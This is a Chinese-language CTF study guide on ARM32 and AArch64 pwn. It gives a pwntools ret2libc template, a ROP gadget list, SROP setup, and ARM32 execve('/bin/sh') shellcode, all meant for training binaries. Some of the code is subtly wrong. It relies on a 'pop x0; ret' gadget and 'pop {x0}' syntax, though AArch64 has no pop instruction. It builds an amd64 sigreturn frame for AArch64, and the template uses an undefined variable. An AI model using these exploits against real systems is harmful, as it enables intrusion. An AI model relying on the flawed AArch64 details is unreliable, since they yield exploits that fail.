# ARM / AArch64 Pwn 专项

CTF 中非 x86 架构的 pwn 题越来越多，ARM（32位）和 AArch64（64位）是最常见的。本文档系统梳理 ARM 架构 pwn 的利用技巧。

## 架构基础

### AArch64（ARM64）调用约定

| 项目 | x86-64 | AArch64 |
|------|--------|---------|
| 参数1 | rdi | x0 |
| 参数2 | rsi | x1 |
| 参数3 | rdx | x2 |
| 参数4 | rcx | x3 |
| 参数5 | r8 | x4 |
| 参数6 | r9 | x5 |
| 栈参数 | 栈 | x6-x7，然后栈 |
| 返回值 | rax | x0 |
| 栈对齐 | 16 字节 | 16 字节 |
| 返回地址 | 栈上（ret 弹到 rip） | x30（lr）寄存器 |
| syscall 号 | rax | x8 |

**关键差异：返回地址存在 x30（lr），不在栈上。** 栈溢出不会直接覆盖返回地址，需要：
- 覆盖被保存的 x30（在栈上，函数 prologue 中 `stp x29, x30, [sp, #-N]!`）
- 或覆盖 x29（fp）实现 stack pivot
- 或覆盖其他被保存的寄存器

### ARM32 调用约定

| 项目 | 值 |
|------|-----|
| 参数1-4 | r0-r3 |
| 栈参数 | 栈 |
| 返回值 | r0 |
| 返回地址 | r14（lr） |
| syscall 号 | r7（swi 0） |

ARM32 有 ARM 模式（4字节指令）和 Thumb 模式（2字节指令），通过 bx 切换（地址最低位为 1 进入 Thumb）。

## AArch64 栈溢出

### 找到 x30 偏移

```python
from pwn import *
context.arch = 'aarch64'

# 生成 cyclic
payload = cyclic(200)
# 崩溃后读 x30 的值
# x30 = core.regs['x30']
offset = cyclic_find(x30_value)  # AArch64 用 4 字节 cyclic
```

### ret2libc 模板（AArch64）

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'aarch64'
context.binary = elf = ELF('./vuln')
libc = ELF('./libc.so.6')

p = process('./vuln')
OFFSET = 0x48  # buf 到 saved x30 的距离

# === Stage 1: leak libc ===
# AArch64 没有 PLT 调用约定的直接 ret2plt，需要用 rop 链设置 x0 然后 bl
# 找 gadget: ldr x0, [sp]; ret 或 pop x0; ret
ldr_x0_ret = elf.search(asm('ldr x0, [sp]; ret'), executable=True)  # 可能不存在
# 替代：用 blr x3（函数指针调用）或 set x0 via gadgets

# 更常见：用 printf/puts 的 GOT leak
pop_x3_ret = 0x401234  # pop x3; ret
# x0 设置较难，通常用程序已有的调用点

# 简化：如果程序有 leak 功能直接用
# ...

# === Stage 2: system("/bin/sh") ===
libc.address = leaked - libc.sym['printf']
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']

# AArch64 ROP：设置 x0 = /bin/sh，然后 bl system
# 需要 pop x0; ret gadget
pop_x0_ret = next(libc.search(asm('pop x0; ret')))

payload  = b'A' * OFFSET
payload += p64(pop_x0_ret)
payload += p64(binsh)
payload += p64(system)  # 注意 AArch64 的 "ret" 是 ret，不需要额外对齐 gadget

p.sendlineafter(b'> ', payload)
p.interactive()
```

## AArch64 ROP 技巧

### 常见 gadget

```python
# 寄存器加载
pop {x0}; ret          # 设置 x0
pop {x0, x1}; ret      # 设置 x0, x1
pop {x0, x1, x2}; ret  # 设置前三参数
ldr x0, [sp, #offset]; ret  # 从栈加载到 x0

# 函数调用
blr x3                # 调用 x3 指向的函数（x0-x2 作为参数）
blr x8                # 调用 x8
```

### AArch64 没有 `ret` 对齐问题

x86-64 需要 16 字节栈对齐（movaps），AArch64 的函数调用要求 **sp 必须 16 字节对齐**（`bl` 指令时）。但因为 ROP 链每个 gadget 消耗 8 字节，sp 始终保持 16 对齐，所以**不需要额外的 ret gadget**。

### 控制 x0 的技巧

AArch64 设置 x0 比 x86 难，因为 `pop x0; ret` gadget 不一定有。替代方案：

1. **`mov x0, sp; bl x3`** — 用栈上数据作为 x0
2. **`ldr x0, [xN]; bl x3`** — 从寄存器指向的内存加载
3. **直接利用程序已有逻辑** — 找到会调用某函数且 x0 可控制的代码片段
4. **SROP** — sigreturn 可以完全控制所有寄存器

## AArch64 SROP

AArch64 的 sigreturn 系统调用号是 139（`svc #0` with x8=139）。

```python
# 构造 rt_sigframe
frame = SigreturnFrame(kernel='amd64')  # pwntools 对 aarch64 的支持
frame.x0 = binsh
frame.x8 = 221  # execve
frame.pc = libc.sym['syscall']  # 或 svc #0; ret
```

## ARM64 堆利用

ARM64 的堆利用和 x86-64 原理相同（glibc 相同），但：
- 指针大小 8 字节（与 x86-64 相同）
- safe-linking 同样适用
- tcache/fastbin/unsorted bin 机制完全一致
- 区别只在 ROP 和 shellcode

## ARM32 注意事项

### 模式切换

```python
# 地址最低位 = 1 → Thumb 模式
# 跳转到 Thumb 代码时，地址 + 1
thumb_func = 0x0001234 | 1
```

### ARM32 shellcode

```python
# execve("/bin/sh", 0, 0) - ARM32
shellcode = asm('''
    .code 32
    adr r0, binsh
    mov r1, #0
    mov r2, #0
    mov r7, #11
    svc #0
binsh:
    .asciz "/bin/sh"
''', arch='arm')

# 或 Thumb 模式
shellcode = asm('''
    .code 16
    adr r0, binsh
    movs r1, #0
    movs r2, #0
    movs r7, #11
    svc #0
    .align 2
binsh:
    .asciz "/bin/sh"
''', arch='arm')
```

## 交叉编译与调试

```bash
# 交叉编译
aarch64-linux-gnu-gcc -static -o vuln vuln.c
arm-linux-gnueabihf-gcc -static -o vuln vulc.c

# 用 qemu-user 运行
qemu-aarch64 -L /usr/aarch64-linux-gnu ./vuln
qemu-arm -L /usr/arm-linux-gnueabihf ./vuln

# gdb-multiarch 调试
gdb-multiarch ./vuln
(gdb) set architecture aarch64
(gdb) target remote :1234
# 另一终端
qemu-aarch64 -g 1234 ./vuln
```

## pwntools AArch64 模板

```python
from pwn import *

context.arch = 'aarch64'
context.os = 'linux'
context.bits = 64

# 生成 shellcode
shellcode = shellcraft.aarch64.execve('/bin/sh', 0, 0)
print(asm(shellcode))

# cyclic
cyclic(200)  # 4 字节一组
cyclic_find(0x61616161)  # 找偏移
```

## 常见 CTF ARM 题型

1. **ARM32 栈溢出 + ret2libc** — 利用 bl 指令调用 system
2. **AArch64 格式化字符串** — 原理同 x86，但 `%p` 打印的是寄存器
3. **AArch64 堆利用** — glibc 机制与 x86 相同
4. **ARM 内核 pwn** — 利用 syscall table 或 commit_creds
5. **QEMU 逃逸** — 漏洞在 QEMU 用户态模拟中

## 关键差异速查

| 特性 | x86-64 | AArch64 | ARM32 |
|------|--------|---------|-------|
| 返回地址 | 栈上 | x30 | r14 (lr) |
| 栈对齐 gadget | 需要 `ret` | 不需要 | 不需要 |
| syscall 指令 | syscall | svc #0 | svc #0 |
| syscall 号 | rax | x8 | r7 |
| 前 6 参数 | rdi rsi rdx rcx r8 r9 | x0-x5 | r0-r3 |
| 小工具丰富度 | 极高 | 中等 | 中等 |

## 参考

- ROP 基础：见 rop-and-shellcode.md
- SROP：见 rop-advanced.md
- 堆利用：见 heap-techniques.md / safe-linking-deep.md
